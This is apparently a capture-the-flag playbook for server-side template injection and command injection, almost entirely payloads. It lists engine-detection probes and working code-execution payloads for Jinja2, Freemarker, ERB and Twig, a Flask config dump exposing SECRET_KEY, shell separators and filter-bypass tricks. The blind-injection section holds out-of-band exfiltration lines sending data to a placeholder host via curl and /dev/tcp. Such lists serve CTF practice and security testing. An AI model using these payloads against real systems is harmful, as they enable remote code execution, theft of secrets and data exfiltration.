# SSTI & command-injection playbook

Both are EXECUTED-class: the app runs your input. Get eval, escape to Python/shell, read the flag.

## SSTI — detect
Input must be reflected into a *rendered template*, not just echoed as HTML.
```
{{7*7}}      → 49        ⇒ Jinja2/Twig
{{7*'7'}}    → 7777777 (Jinja) / error (Twig)   ← disambiguates
${7*7}       → 49        ⇒ Freemarker / Spring EL / JSP
#{7*7}       → 49        ⇒ Ruby (Slim/Thymeleaf)
<%= 7*7 %>   → 49        ⇒ ERB (Ruby)
{7*7}        → literal   ⇒ NOT a template (pivot away)
```
If `{{7*7}}` shows up literally in a `value="..."`, it's plain reflection — Flask `render_template` with a variable, not `render_template_string`. Not exploitable there.

## SSTI — Jinja2 to RCE
```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('cat /flag*').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}          ← find Popen index, then call it
{{ config }}                                            ← Flask: dumps SECRET_KEY & more
{{ get_flashed_messages.__globals__.__builtins__.open('/flag').read() }}
```
Filtered `_`/`.`/`[]`? use `|attr('...')`, `request.args.x`, `['\x5f\x5fclass\x5f\x5f']`, or `{% ... %}` blocks.

## SSTI — other engines
- **Freemarker:** `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag")}`
- **ERB:** `<%= \`cat /flag\` %>` / `<%= system('cat /flag') %>`
- **Twig:** `{{ ['id']|filter('system') }}` / `{{ _self.env.registerUndefinedFilterCallback('system') }}`

## Command injection — detect
Input reaches a shell (ping, nslookup, image/pdf convert, filename, git). Try separators:
```
; id          | id          & id
$(id)         `id`          %0aid          \nid
```

## Command injection — blind
No output? go time-based or OOB:
```
; sleep 5                              ← response delay confirms
; curl http://YOUR-HOST/$(id|base64)   ← OOB exfil
; cat /flag* > /dev/tcp/YOUR-HOST/443
```

## Command injection — filter bypass
- spaces blocked → `${IFS}`, `{cat,/flag}`, `<`, tab
- slashes blocked → `${PATH:0:1}`, `${HOME}`
- keyword blocked → `c''at /fl""ag`, `/bin/c?t /fl*`, `$(rev<<<galf/tac)`
- read the flag: `cat /flag*`, `head /flag`, `find / -name 'flag*' 2>/dev/null`

## Where the flag lives
`/flag`, `/flag.txt`, `/root/flag`, an **env var** (`env`, `{{ config }}`, `printenv`), or app source (read the real query/secret and pivot). Always try env — many challenges put it there.
